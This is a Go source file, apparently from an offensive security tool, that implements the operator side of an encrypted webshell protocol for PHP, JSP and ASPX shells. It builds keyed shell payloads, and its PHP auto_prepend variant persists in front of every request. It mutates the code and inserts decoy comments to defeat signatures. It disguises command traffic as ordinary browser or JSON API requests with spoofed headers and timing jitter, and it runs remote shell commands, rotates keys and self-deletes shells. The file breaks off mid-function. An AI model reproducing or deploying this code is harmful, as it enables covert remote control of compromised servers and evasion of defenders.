package scanner

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"crypto/subtle"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"math/big"
	"net/http"
	"regexp"
	"strings"
	"time"
)

// 加密 webshell 协议 v2。
//
// 设计目标（P0）：
//   - 密钥只存在于载荷源码中，不再随请求发送（旧版把 pwd=<密码> 和密文一起发，
//     任何被动抓包者都能直接解密，等于没有加密）。
//   - 命令与响应都走 AEAD：PHP/JSP 用 AES-256-GCM，ASPX(.NET Framework) 用
//     AES-256-CBC + HMAC-SHA256（Encrypt-then-MAC）。
//   - 时间戳参与认证（GCM 的 AAD / CBC 的 MAC 覆盖），并校验 ±300s 窗口；
//     令牌本身作为重放键，shell 侧维护 10 分钟重放缓存，重放一律 404。
//   - 请求载体随机：每次生成 shell 时随机选择随机命名的 HTTP 头或表单字段。
//   - 认证/解密/重放失败统一返回 404 伪装页，不做任何可区分的错误提示。
//   - 支持密钥轮换：旧的密钥发 R 操作，shell 将新密钥写入旁路文件（PHP 还会
//     尝试就地改写自身源码），后续请求使用新密钥。
//   - Windows/Linux 双栈：PHP/JSP/ASPX 均按目标 OS 选择 cmd.exe /c 或 /bin/sh -c。

const (
	ShellProtocolLegacy = "legacy"
	ShellProtocolV2     = "v2"

	shellV2Version     byte = 0x02
	shellV2GCMHeader        = 1 + 12 + 8
	shellV2CBCHeader        = 1 + 16 + 8
	shellV2GCMOverhead      = 16
	shellV2MACTagLen        = 32
	shellV2MaxSkew          = 5 * time.Minute
	shellV2AAD              = "jingwei-webshell-v2"
)

// ShellCryptoMode selects the AEAD construction used by a v2 payload. PHP and
// JSP have native AES-GCM; ASPX targets classic .NET Framework where AES-GCM is
// not universally available, so it uses AES-CBC + HMAC-SHA256.
type ShellCryptoMode string

const (
	ShellCryptoGCM     ShellCryptoMode = "gcm"
	ShellCryptoCBCHMAC ShellCryptoMode = "cbc-hmac"
)

func ShellCryptoModeForType(shellType string) ShellCryptoMode {
	if strings.EqualFold(strings.TrimSpace(shellType), "aspx") {
		return ShellCryptoCBCHMAC
	}
	return ShellCryptoGCM
}

// GenerateShellKey returns a fresh 256-bit key.
func GenerateShellKey() ([]byte, error) {
	key := make([]byte, 32)
	if _, err := rand.Read(key); err != nil {
		return nil, fmt.Errorf("生成 webshell 密钥失败: %w", err)
	}
	return key, nil
}

// EncodeShellKey renders a key for storage/transport as unpadded base64url.
func EncodeShellKey(key []byte) string {
	return base64.RawURLEncoding.EncodeToString(key)
}

// DecodeShellKey accepts base64url (with or without padding) and standard
// base64 so keys survive manual edits/copies.
func DecodeShellKey(encoded string) ([]byte, error) {
	s := strings.TrimSpace(encoded)
	if s == "" {
		return nil, errors.New("webshell 密钥为空")
	}
	if raw, err := base64.RawURLEncoding.DecodeString(strings.TrimRight(s, "=")); err == nil && len(raw) == 32 {
		return raw, nil
	}
	if raw, err := base64.StdEncoding.DecodeString(s); err == nil && len(raw) == 32 {
		return raw, nil
	}
	return nil, errors.New("webshell 密钥格式无效（需要 32 字节的 base64url）")
}

const shellCarrierAlphabet = "abcdefghijkmnopqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789"

func randomShellString(n int) (string, error) {
	var b strings.Builder
	max := big.NewInt(int64(len(shellCarrierAlphabet)))
	for i := 0; i < n; i++ {
		idx, err := rand.Int(rand.Reader, max)
		if err != nil {
			return "", err
		}
		b.WriteByte(shellCarrierAlphabet[idx.Int64()])
	}
	return b.String(), nil
}

// GenerateShellCarrier returns a random request carrier: either a random HTTP
// header name ("X-...") or a random form parameter name. The shell payload has
// the same name baked in.
func GenerateShellCarrier() (string, error) {
	suffix, err := randomShellString(10)
	if err != nil {
		return "", fmt.Errorf("生成 webshell 载体失败: %w", err)
	}
	flip, err := rand.Int(rand.Reader, big.NewInt(2))
	if err != nil {
		return "", fmt.Errorf("生成 webshell 载体失败: %w", err)
	}
	if flip.Int64() == 0 {
		return "X-" + suffix, nil
	}
	return "jw_" + suffix, nil
}

var shellCarrierPattern = regexp.MustCompile(`^(X-[A-Za-z0-9]{6,24}|[a-z][A-Za-z0-9_]{5,24})$`)

const (
	// shellTokenHeaderMax keeps big tokens out of headers: Tomcat and common
	// nginx/Apache limits reject header lines beyond ~8 KiB, so file chunks
	// travel in the form body even for X- carriers.
	shellTokenHeaderMax = 4096
)

// GenerateShellPassword returns a strong random password for legacy shells.
// Legacy shells still send their password in the clear; this only removes the
// well-known default, it does not make the legacy protocol safe.
func GenerateShellPassword() (string, error) {
	s, err := randomShellString(24)
	if err != nil {
		return "", fmt.Errorf("生成 webshell 口令失败: %w", err)
	}
	return s, nil
}

func randomHex(n int) (string, error) {
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		return "", err
	}
	return hex.EncodeToString(buf), nil
}

// polymorphShellTemplate randomizes every identifier in a template before the
// key/carrier are substituted. Identifier renaming happens first so a random
// carrier (which itself may start with "jw_") can never be mistaken for code.
// A random decoy comment shifts the file hash and breaks static signatures.
func polymorphShellTemplate(shellType, tmpl string) (string, error) {
	token, err := randomShellString(8)
	if err != nil {
		return "", err
	}
	decoy, err := randomHex(8)
	if err != nil {
		return "", err
	}
	switch shellType {
	case "jsp":
		upper := strings.ToUpper(token)
		tmpl = regexp.MustCompile(`\bJW`).ReplaceAllString(tmpl, "Q"+upper)
		tmpl = regexp.MustCompile(`\bjw`).ReplaceAllString(tmpl, "m"+strings.ToLower(token))
		tmpl = strings.Replace(tmpl, "<%!\n", "<%-- "+decoy+" --%>\n<%!\n", 1)
	case "aspx":
		upper := strings.ToUpper(token)
		tmpl = regexp.MustCompile(`\bJW`).ReplaceAllString(tmpl, "K"+upper)
		tmpl = strings.Replace(tmpl, "<script runat=\"server\">\n", "<script runat=\"server\">\n// "+decoy+"\n", 1)
	default:
		prefix := "p" + token
		tmpl = strings.ReplaceAll(tmpl, "$jw", "$"+prefix)
		tmpl = strings.ReplaceAll(tmpl, "jw_", prefix+"_")
		tmpl = strings.Replace(tmpl, "<?php\n", "<?php\n/* "+decoy+" */\n", 1)
	}
	return tmpl, nil
}

// randomShellPad returns a random alphanumeric padding field. Padding makes the
// request/response ciphertext length vary independently of the payload size.
func randomShellPad(max int) string {
	if max <= 0 {
		return ""
	}
	n, err := rand.Int(rand.Reader, big.NewInt(int64(max)))
	if err != nil {
		return ""
	}
	s, err := randomShellString(1 + int(n.Int64()))
	if err != nil {
		return ""
	}
	return s
}

// finalizeShellPayload records the SHA-256 of the deployable source so an
// operator can verify what actually landed on the target.
func finalizeShellPayload(p ShellPayload) ShellPayload {
	sum := sha256.Sum256([]byte(p.Content))
	p.SHA256 = hex.EncodeToString(sum[:])
	return p
}

func jwMAC(key []byte, label string) []byte {
	h := hmac.New(sha256.New, key)
	h.Write([]byte(label))
	return h.Sum(nil)
}

// sealShellToken encrypts one protocol message. The returned token is unpadded
// base64url over either:
//
//	GCM:     ver(1) | nonce(12) | ts(8) | ciphertext+tag
//	CBC-MAC: ver(1) | iv(16)    | ts(8) | ciphertext | hmac(32)
//
// The version/nonce/iv/timestamp header is authenticated: GCM uses it as AAD
// and CBC-HMAC includes it in the MAC. Tampering with the timestamp therefore
// breaks authentication instead of extending a captured request's life.
func sealShellToken(key []byte, mode ShellCryptoMode, plaintext []byte, now time.Time) (string, error) {
	if len(key) != 32 {
		return "", errors.New("webshell 密钥必须是 32 字节")
	}
	if now.IsZero() {
		now = time.Now()
	}
	ts := make([]byte, 8)
	binary.BigEndian.PutUint64(ts, uint64(now.Unix()))

	if mode == ShellCryptoCBCHMAC {
		iv := make([]byte, aes.BlockSize)
		if _, err := rand.Read(iv); err != nil {
			return "", err
		}
		encKey := jwMAC(key, shellV2AAD+"/enc")
		macKey := jwMAC(key, shellV2AAD+"/mac")
		block, err := aes.NewCipher(encKey)
		if err != nil {
			return "", err
		}
		padded := pkcs7Pad(plaintext, aes.BlockSize)
		ct := make([]byte, len(padded))
		cipher.NewCBCEncrypter(block, iv).CryptBlocks(ct, padded)
		header := make([]byte, 0, shellV2CBCHeader)
		header = append(header, shellV2Version)
		header = append(header, iv...)
		header = append(header, ts...)
		body := append(append(make([]byte, 0, len(header)+len(ct)), header...), ct...)
		h := hmac.New(sha256.New, macKey)
		h.Write(body)
		token := append(body, h.Sum(nil)...)
		return base64.RawURLEncoding.EncodeToString(token), nil
	}

	block, err := aes.NewCipher(key)
	if err != nil {
		return "", err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return "", err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return "", err
	}
	header := make([]byte, 0, shellV2GCMHeader)
	header = append(header, shellV2Version)
	header = append(header, nonce...)
	header = append(header, ts...)
	sealed := gcm.Seal(nil, nonce, plaintext, header)
	token := append(append(make([]byte, 0, len(header)+len(sealed)), header...), sealed...)
	return base64.RawURLEncoding.EncodeToString(token), nil
}

// openShellToken reverses sealShellToken after authenticating the header. The
// timestamp is checked after authentication so a forged clock cannot bypass it.
func openShellToken(key []byte, mode ShellCryptoMode, token string, now time.Time) ([]byte, error) {
	pt, _, err := openShellTokenWithKeys([][]byte{key}, mode, token, now)
	return pt, err
}

// openShellTokenWithKeys tries each candidate key in order and returns the
// plaintext together with the index that worked. This is the wire-level half of
// key-rotation atomicity: a shell that just rotated still has in-flight requests
// and replies sealed with the previous key, so a reader that only knows the new
// key would treat them as auth failures. The caller decides which keys are still
// eligible (during the transition window) — this function never guesses.
// Timestamp/nonce authentication still happens per key via openShellTokenKey, so
// trying a second key cannot bypass the replay or skew checks.
func openShellTokenWithKeys(keys [][]byte, mode ShellCryptoMode, token string, now time.Time) ([]byte, int, error) {
	var lastErr error
	tried := 0
	for i, key := range keys {
		if len(key) != 32 {
			continue
		}
		tried++
		pt, err := openShellTokenKey(key, mode, token, now)
		if err == nil {
			return pt, i, nil
		}
		lastErr = err
	}
	if tried == 0 {
		return nil, -1, errors.New("webshell 密钥必须是 32 字节")
	}
	return nil, -1, lastErr
}

// openShellTokenKey is the single-key decrypt core shared by openShellToken and
// openShellTokenWithKeys.
func openShellTokenKey(key []byte, mode ShellCryptoMode, token string, now time.Time) ([]byte, error) {
	if len(key) != 32 {
		return nil, errors.New("webshell 密钥必须是 32 字节")
	}
	if now.IsZero() {
		now = time.Now()
	}
	raw, err := base64.RawURLEncoding.DecodeString(strings.TrimSpace(token))
	if err != nil {
		return nil, errors.New("令牌不是合法的 base64url")
	}
	if len(raw) < 1 || raw[0] != shellV2Version {
		return nil, errors.New("令牌版本不匹配")
	}

	if mode == ShellCryptoCBCHMAC {
		if len(raw) < shellV2CBCHeader+shellV2MACTagLen+aes.BlockSize {
			return nil, errors.New("令牌长度不足")
		}
		body := raw[:len(raw)-shellV2MACTagLen]
		tag := raw[len(raw)-shellV2MACTagLen:]
		macKey := jwMAC(key, shellV2AAD+"/mac")
		h := hmac.New(sha256.New, macKey)
		h.Write(body)
		if subtle.ConstantTimeCompare(tag, h.Sum(nil)) != 1 {
			return nil, errors.New("令牌认证失败")
		}
		encKey := jwMAC(key, shellV2AAD+"/enc")
		block, err := aes.NewCipher(encKey)
		if err != nil {
			return nil, err
		}
		iv := body[1:17]
		if len(body) < shellV2CBCHeader+aes.BlockSize {
			return nil, errors.New("令牌长度不足")
		}
		ct := body[shellV2CBCHeader:]
		if len(ct)%aes.BlockSize != 0 {
			return nil, errors.New("密文长度非法")
		}
		pt := make([]byte, len(ct))
		cipher.NewCBCDecrypter(block, iv).CryptBlocks(pt, ct)
		pt = pkcs7Unpad(pt, aes.BlockSize)
		if err := checkShellTimestamp(body[17:25], now); err != nil {
			return nil, err
		}
		return pt, nil
	}

	if len(raw) < shellV2GCMHeader+shellV2GCMOverhead {
		return nil, errors.New("令牌长度不足")
	}
	header := raw[:shellV2GCMHeader]
	nonce := header[1:13]
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	pt, err := gcm.Open(nil, nonce, raw[shellV2GCMHeader:], header)
	if err != nil {
		return nil, errors.New("令牌认证失败")
	}
	if err := checkShellTimestamp(header[13:21], now); err != nil {
		return nil, err
	}
	return pt, nil
}

func checkShellTimestamp(raw []byte, now time.Time) error {
	if len(raw) != 8 {
		return errors.New("时间戳长度非法")
	}
	ts := int64(binary.BigEndian.Uint64(raw))
	diff := now.Unix() - ts
	if diff < 0 {
		diff = -diff
	}
	if time.Duration(diff)*time.Second > shellV2MaxSkew {
		return errors.New("令牌时间戳超出允许窗口")
	}
	return nil
}

func pkcs7Pad(data []byte, blockSize int) []byte {
	padding := blockSize - len(data)%blockSize
	pad := make([]byte, padding)
	for i := range pad {
		pad[i] = byte(padding)
	}
	return append(append([]byte{}, data...), pad...)
}

func pkcs7Unpad(data []byte, blockSize int) []byte {
	if len(data) == 0 || len(data)%blockSize != 0 {
		return data
	}
	padding := int(data[len(data)-1])
	if padding <= 0 || padding > blockSize || padding > len(data) {
		return data
	}
	for _, b := range data[len(data)-padding:] {
		if int(b) != padding {
			return data
		}
	}
	return data[:len(data)-padding]
}

func shellWireOp(op byte, payload []byte) []byte {
	return []byte(string(op) + "|" + base64.RawURLEncoding.EncodeToString(payload) + "|" + randomShellPad(40))
}

func shellWirePing() []byte {
	return []byte("P|" + randomShellPad(24))
}

func shellWireRotate(newKey []byte) []byte {
	return shellWireOp('R', newKey)
}

func shellWireDelete() []byte {
	return shellWireOp('D', nil)
}

// Self-delete acknowledgements. The marker deliberately avoids a leading word
// "JW"/"jw" so the polymorphic renamer (which rewrites those prefixes in
// JSP/ASPX/PHP templates) leaves the literal intact.
const (
	ShellSelfDeleteOK     = "__JWDEL_OK__"
	ShellSelfDeleteFailed = "__JWDEL_FAIL__"
)

// DeleteShellSelf asks a v2 shell to unlink its own file and key sidecar. It
// only proves the shell *tried*; call VerifyShellRemoved afterwards to confirm
// the endpoint no longer speaks the protocol (404 or marker gone).
func DeleteShellSelf(ctx context.Context, c *DeepClient, shellURL string, p ShellPayload) (string, error) {
	if p.Protocol != ShellProtocolV2 {
		return "", errors.New("只有加密 v2 webshell 支持自删除")
	}
	req, err := p.v2Request(shellURL, shellWireDelete())
	if err != nil {
		return "", err
	}
	resp := c.Do(ctx, req)
	if resp.Error != "" {
		return "", resp.transportErr()
	}
	if resp.StatusCode >= 400 {
		return "", fmt.Errorf("shell 返回 HTTP %d，自删除请求被拒绝", resp.StatusCode)
	}
	out, err := decodeShellResponse(p, resp.Body)
	if err != nil {
		return "", fmt.Errorf("自删除回执无效: %v", err)
	}
	return strings.TrimSpace(out), nil
}

// VerifyShellRemoved treats a shell as gone when the protocol probe fails and
// either the URL returns 404/410 or the response no longer carries a valid
// protocol reply. Ambiguous responses (403, 5xx, transport errors) are not
// counted as removed.
func VerifyShellRemoved(ctx context.Context, c *DeepClient, shellURL string, p ShellPayload) (bool, string) {
	alive, note := CheckShellAlive(ctx, c, shellURL, p)
	if alive {
		return false, "shell 仍响应协议请求"
	}
	resp := c.Do(ctx, DeepRequest{Method: http.MethodGet, URL: shellURL})
	switch {
	case resp.Error != "":
		return false, "复核请求失败：" + resp.Error + "（协议探测：" + note + "）"
	case resp.StatusCode == http.StatusNotFound || resp.StatusCode == http.StatusGone:
		return true, fmt.Sprintf("HTTP %d，协议请求已被拒绝", resp.StatusCode)
	case resp.StatusCode >= 200 && resp.StatusCode < 400:
		if _, err := decodeShellResponse(p, resp.Body); err != nil {
			return true, fmt.Sprintf("HTTP %d，响应中无协议标记", resp.StatusCode)
		}
		return false, "响应仍包含有效协议回执"
	}
	return false, fmt.Sprintf("HTTP %d，无法确认已删除", resp.StatusCode)
}

func shellWireExec(command string) []byte {
	return shellWireOp('E', []byte(command))
}

const (
	shellResponseGzipThreshold = 256
	shellResponseMaxBytes      = 32 << 20
)

// shellResponsePlain renders the plaintext the deployed shell encrypts:
//
//	OK|<flag>|<base64url data>|<random padding>
//
// flag "1" means the data is gzip-compressed. Decoders also accept the older
// "OK|<base64url data>" form so a rotation or rolling upgrade stays compatible.
func shellResponsePlain(output []byte) string {
	flag := "0"
	data := output
	if len(output) >= shellResponseGzipThreshold {
		var buf bytes.Buffer
		zw := gzip.NewWriter(&buf)
		if _, err := zw.Write(output); err == nil && zw.Close() == nil {
			flag = "1"
			data = buf.Bytes()
		}
	}
	return "OK|" + flag + "|" + base64.RawURLEncoding.EncodeToString(data) + "|" + randomShellPad(16)
}

// shellJitter randomizes the request cadence slightly so a sequence of
// operations does not present a machine-perfect timing signature.
func shellJitter() {
	n, err := rand.Int(rand.Reader, big.NewInt(50))
	if err != nil {
		return
	}
	time.Sleep((10 + time.Duration(n.Int64())) * time.Millisecond)
}

// buildShellPayloadV2 renders a keyed, AEAD-protected shell for one of
// php/jsp/aspx. The key never appears in requests; only in the deployed file.
func buildShellPayloadV2(shellType string, key []byte, carrier string) (ShellPayload, error) {
	shellType = strings.ToLower(strings.TrimSpace(shellType))
	if shellType != "php" && shellType != "jsp" && shellType != "aspx" {
		return ShellPayload{}, fmt.Errorf("不支持的加密 shell 类型: %s", shellType)
	}
	if len(key) != 32 {
		return ShellPayload{}, errors.New("webshell 密钥必须是 32 字节")
	}
	carrier = strings.TrimSpace(carrier)
	if !shellCarrierPattern.MatchString(carrier) {
		return ShellPayload{}, errors.New("webshell 载体名称无效")
	}
	build, err := randomHex(8)
	if err != nil {
		return ShellPayload{}, err
	}
	repl := strings.NewReplacer(
		"{{KEY}}", base64.StdEncoding.EncodeToString(key),
		"{{CARRIER}}", carrier,
		"{{BUILD}}", build,
	)
	var tmpl string
	switch shellType {
	case "jsp":
		tmpl = shellV2JSPTemplate
	case "aspx":
		tmpl = shellV2ASPXTemplate
	default:
		tmpl = shellV2PHPTemplate
	}
	tmpl = strings.ReplaceAll(tmpl, "{{PHP_FILE_SUPPORT}}", shellV2PHPFileSupport)
	tmpl, err = polymorphShellTemplate(shellType, tmpl)
	if err != nil {
		return ShellPayload{}, err
	}
	content := repl.Replace(tmpl)
	sum := sha256.Sum256([]byte(content))
	p := ShellPayload{
		Type:       shellType,
		Protocol:   ShellProtocolV2,
		Key:        append([]byte{}, key...),
		Carrier:    carrier,
		KeyVersion: 1,
		Filename:   "shell." + shellType,
		Content:    content,
		Marker:     "Not Found",
		SHA256:     hex.EncodeToString(sum[:]),
		Build:      build,
	}
	return p, nil
}

// BuildShellPayloadV2 is the exported builder used by the server layer.
func BuildShellPayloadV2(shellType string, key []byte, carrier string) (ShellPayload, error) {
	return buildShellPayloadV2(shellType, key, carrier)
}

// BuildPHPSemiPersistPayloadV2 renders the auto_prepend_file variant. It speaks
// the same v2 protocol, but requests without a valid token return to the
// originally requested script instead of answering 404, so it can sit in front
// of every PHP request without breaking the site.
func BuildPHPSemiPersistPayloadV2(key []byte, carrier string) (ShellPayload, error) {
	if len(key) != 32 {
		return ShellPayload{}, errors.New("webshell 密钥必须是 32 字节")
	}
	carrier = strings.TrimSpace(carrier)
	if !shellCarrierPattern.MatchString(carrier) {
		return ShellPayload{}, errors.New("webshell 载体名称无效")
	}
	build, err := randomHex(8)
	if err != nil {
		return ShellPayload{}, err
	}
	repl := strings.NewReplacer(
		"{{KEY}}", base64.StdEncoding.EncodeToString(key),
		"{{CARRIER}}", carrier,
		"{{BUILD}}", build,
	)
	tmpl := strings.ReplaceAll(shellV2PHPPersistTemplate, "{{PHP_FILE_SUPPORT}}", shellV2PHPFileSupport)
	tmpl, err = polymorphShellTemplate("php", tmpl)
	if err != nil {
		return ShellPayload{}, err
	}
	content := repl.Replace(tmpl)
	sum := sha256.Sum256([]byte(content))
	return ShellPayload{
		Type:       "php",
		Protocol:   ShellProtocolV2,
		Key:        append([]byte{}, key...),
		Carrier:    carrier,
		KeyVersion: 1,
		Filename:   "prepend.php",
		Content:    content,
		SHA256:     hex.EncodeToString(sum[:]),
		Build:      build,
	}, nil
}

func (p ShellPayload) v2Request(shellURL string, wire []byte) (DeepRequest, error) {
	if len(p.Key) != 32 {
		return DeepRequest{}, errors.New("加密 webshell 缺少密钥")
	}
	if !shellCarrierPattern.MatchString(p.Carrier) {
		return DeepRequest{}, errors.New("加密 webshell 载体无效")
	}
	shellJitter()
	token, err := sealShellToken(p.Key, ShellCryptoModeForType(p.Type), wire, time.Now())
	if err != nil {
		return DeepRequest{}, err
	}
	req := DeepRequest{Method: "POST", URL: shellURL, Headers: shellBusinessHeaders()}
	// 大 token 一律走 body：Tomcat/nginx 对单条 header 有 ~8KiB 上限。
	if strings.HasPrefix(p.Carrier, "X-") && len(token) <= shellTokenHeaderMax {
		req.Headers[p.Carrier] = token
		return req, nil
	}
	// 伪装成 JSON API：token 藏在业务响应结构的字段里，而不是裸表单参数。
	// 壳侧按 carrier 名从 json_decode 的结果里取，两边约定一致。
	req.Body = shellBusinessJSONBody(p.Carrier, token)
	req.BodyType = "json"
	return req, nil
}

// ShellRequestTokenFromHTTP 从收到的 HTTP 请求里取 token，与壳侧 PHP 的提取
// 逻辑保持一致（header → POST/GET → JSON body）。桩服务器、自检与任何需要
// 复现壳行为的代码都应走它，避免各处各写一套导致格式漂移。
func ShellRequestTokenFromHTTP(r *http.Request, carrier string) string {
	if strings.HasPrefix(carrier, "X-") {
		if v := r.Header.Get(carrier); v != "" {
			return v
		}
	}
	if v := r.PostFormValue(carrier); v != "" {
		return v
	}
	if v := r.URL.Query().Get(carrier); v != "" {
		return v
	}
	// JSON body：ParseForm 已经读过 body 时要重新取，所以这里独立读一次。
	body, err := io.ReadAll(io.LimitReader(r.Body, shellResponseMaxBytes))
	if err != nil || len(body) == 0 {
		return ""
	}
	var obj map[string]any
	if err := json.Unmarshal(body, &obj); err != nil {
		return ""
	}
	if v, ok := obj[carrier].(string); ok {
		return v
	}
	return ""
}

// shellRequestToken 从已构造的请求里取回 token，供测试与自检复用。
// 载体可能是 header 或 JSON body 字段，两种都要认。
func shellRequestToken(req DeepRequest, carrier string) string {
	if strings.HasPrefix(carrier, "X-") {
		if v, ok := req.Headers[carrier]; ok && v != "" {
			return v
		}
	}
	if req.BodyType == "json" {
		var obj map[string]any
		if err := json.Unmarshal([]byte(req.Body), &obj); err == nil {
			if v, ok := obj[carrier].(string); ok {
				return v
			}
		}
		return ""
	}
	return strings.TrimPrefix(req.Body, carrier+"=")
}

// shellBusinessHeaders 返回一组常见业务请求头。真实 API 客户端总会带
// User-Agent / Accept / Accept-Language / Referer；只发一个裸 POST 加自定义头
// 在流量侧非常显眼（这也是「自定义 X- 头 + 无 UA」被流量设备盯上的原因）。
// 每个壳随机挑一套，避免所有会话共用同一指纹。
func shellBusinessHeaders() map[string]string {
	agents := []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
		"axios/1.7.9",
		"okhttp/4.12.0",
	}
	accepts := []string{"application/json, text/plain, */*", "application/json", "*/*"}
	langs := []string{"zh-CN,zh;q=0.9,en;q=0.8", "en-US,en;q=0.9", "zh-CN,zh;q=0.9"}
	refs := []string{"", "", "https://www.baidu.com/", "https://www.google.com/"}

	pick := func(list []string) string {
		if len(list) == 0 {
			return ""
		}
		n, err := rand.Int(rand.Reader, big.NewInt(int64(len(list))))
		if err != nil {
			return list[0]
		}
		return list[n.Int64()]
	}
	h := map[string]string{
		"User-Agent":      pick(agents),
		"Accept":          pick(accepts),
		"Accept-Language": pick(langs),
		// 必须声明 identity：壳的响应是 base64url 文本，客户端靠正则
		// `[A-Za-z0-9_-]{40,}` 从响应体里扫 token。一旦服务端（nginx gzip on、
		// CDN、mod_deflate）把响应压成二进制，正则就扫不到东西，表现为
		// 「令牌不是合法的 base64url」。
		// 2026-12-12 在 WordPress 靶场上实测踩到：加了 gzip 后壳明明活着，
		// 注入却报「目标回显的不是加密 v2 协议报文（125 字节 gzip）」。
		// 大输出由壳自己 gzencode（jw_reply），不需要 HTTP 层再压一层。
		"Accept-Encoding": "identity",
		"Connection":      "keep-alive",
		// X-Requested-With 是 jQuery/AJAX 的标准头，带上它请求更像前端调用。
		"X-Requested-With": "XMLHttpRequest",
	}
	if ref := pick(refs); ref != "" {
		h["Referer"] = ref
	}
	return h
}

// shellBusinessJSONBody 把 token 塞进一个看起来像业务接口的 JSON 请求体。
// 除 token 外还带几个无害字段，让请求体有正常的业务形状（而不是只有一个
// 神秘参数），流量设备按字段名做规则匹配时也更难命中。
func shellBusinessJSONBody(carrier, token string) string {
	fields := []string{"page", "size", "timestamp", "version", "lang", "client", "trace"}
	decoys := map[string]any{
		"page":      1,
		"size":      20,
		"timestamp": time.Now().Unix(),
		"version":   "2.4.1",
		"lang":      "zh-CN",
		"client":    "web",
		"trace":     "",
	}
	// 随机挑 2-4 个诱饵字段，数量本身也随机，避免固定形状。
	n, err := rand.Int(rand.Reader, big.NewInt(3))
	count := 2
	if err == nil {
		count = 2 + int(n.Int64())
	}
	obj := map[string]any{carrier: token}
	for i := 0; i < count && i < len(fields); i++ {
		f := fields[i]
		if v, ok := decoys[f]; ok {
			obj[f] = v
		}
	}
	b, err := json.Marshal(obj)
	if err != nil {
		// 兜底：marshal 失败时退回最简形式，通信不能因为伪装失败而中断。
		return `{"` + carrier + `":"` + token + `"}`
	}
	return string(b)
}

var shellResponseTokenPattern = regexp.MustCompile(`[A-Za-z0-9_-]{40,}`)

// shellResponseGzipMagic 是 gzip 的魔数。响应体以它开头说明被中间设备
// （nginx gzip on / CDN / mod_deflate）压过一层，token 藏在压缩流里，
// 直接拿正则扫二进制是扫不到的。
var shellResponseGzipMagic = []byte{0x1f, 0x8b}

// maybeGunzipBody 在响应被 HTTP 层 gzip 压缩时解压出原文。
// 这是防御性兜底：客户端已经声明 Accept-Encoding: identity，但中间设备
// 不一定听话（2026-12-12 在 WordPress 靶场上实测 nginx gzip on 会压）。
// 解压失败就原样返回，不影响既有路径。
func maybeGunzipBody(body string) string {
	if len(body) < 2 || body[0] != shellResponseGzipMagic[0] || body[1] != shellResponseGzipMagic[1] {
		return body
	}
	zr, err := gzip.NewReader(bytes.NewReader([]byte(body)))
	if err != nil {
		return body
	}
	defer zr.Close()
	out, err := io.ReadAll(io.LimitReader(zr, shellResponseMaxBytes))
	if err != nil || len(out) == 0 {
		return body
	}
	return string(out)
}

// decodeShellResponse finds and decrypts the v2 token in a response body. The
// token may be surrounded by noise (PHP notices, WAF pages) so candidates are
// tried longest-first.
func decodeShellResponse(p ShellPayload, body string) (string, error) {
	if len(p.Key) != 32 {
		return "", errors.New("加密 webshell 缺少密钥")
	}
	// 先把可能被 HTTP 层压缩过的响应还原，否则正则扫不到 token。
	body = maybeGunzipBody(body)
	mode := ShellCryptoModeForType(p.Type)
	// 过渡期内 New/Prev 两把密钥都能解响应：轮换瞬间在途的旧密钥回执不再被
	// 当成认证失败；窗口结束后服务端清空 PrevKey，旧密钥自然失效。
	keys := [][]byte{p.Key}
	if len(p.PrevKey) == 32 {
		keys = append(keys, p.PrevKey)
	}
	candidates := []string{strings.TrimSpace(body)}
	seen := map[string]bool{}
	for _, m := range shellResponseTokenPattern.FindAllString(body, -1) {
		if !seen[m] {
			candidates = append(candidates, m)
			seen[m] = true
		}
	}
	var lastErr error
	for _, c := range candidates {
		if c == "" {
			continue
		}
		pt, _, err := openShellTokenWithKeys(keys, mode, c, time.Now())
		if err != nil {
			lastErr = err
			continue
		}
		if len(pt) < 3 || string(pt[:3]) != "OK|" {
			lastErr = errors.New("shell 响应语义异常")
			continue
		}
		rest := string(pt[3:])
		if flag, tail, ok := strings.Cut(rest, "|"); ok && (flag == "0" || flag == "1") {
			encoded := strings.SplitN(tail, "|", 2)[0]
			if encoded == "" {
				if flag == "0" {
					return "", nil
				}
				lastErr = errors.New("压缩响应缺少数据")
				continue
			}
			data, derr := base64.RawURLEncoding.DecodeString(encoded)
			if derr != nil {
				lastErr = derr
				continue
			}
			if flag == "1" {
				zr, zerr := gzip.NewReader(bytes.NewReader(data))
				if zerr != nil {
					lastErr = zerr
					continue
				}
				out, rerr := io.ReadAll(io.LimitReader(zr, shellResponseMaxBytes))
				_ = zr.Close()
				if rerr != nil {
					lastErr = rerr
					continue
				}
				data = out
			}
			return string(data), nil
		}
		enc := rest
		if enc == "" {
			return "", nil
		}
		out, err := base64.RawURLEncoding.DecodeString(enc)
		if err != nil {
			lastErr = err
			continue
		}
		return string(out), nil
	}
	if lastErr == nil {
		lastErr = errors.New("响应中没有可解密的令牌")
	}
	return "", fmt.Errorf("加密 shell 响应解析失败：%v（可能被 WAF 拦截、shell 已失效或密钥不匹配）", lastErr)
}

func runShellCommandV2(ctx context.Context, c *DeepClient, shellURL string, p ShellPayload, command string) (string, error) {
	req, err := p.v2Request(shellURL, shellWireExec(command))
	if err != nil {
		return "", err
	}
	resp := c.Do(ctx, req)
	if resp.Error != "" {
		return "", resp.transportErr()
	}
	if resp.StatusCode >= 400 {
		return "", fmt.Errorf("加密 shell 返回 HTTP %d（认证失败、重放或 shell 已失效）", resp.StatusCode)
	}
	return decodeShellResponse(p, resp.Body)
}

func checkShellAliveV2(ctx context.Context, c *DeepClient, shellURL string, p ShellPayload) (bool, string) {
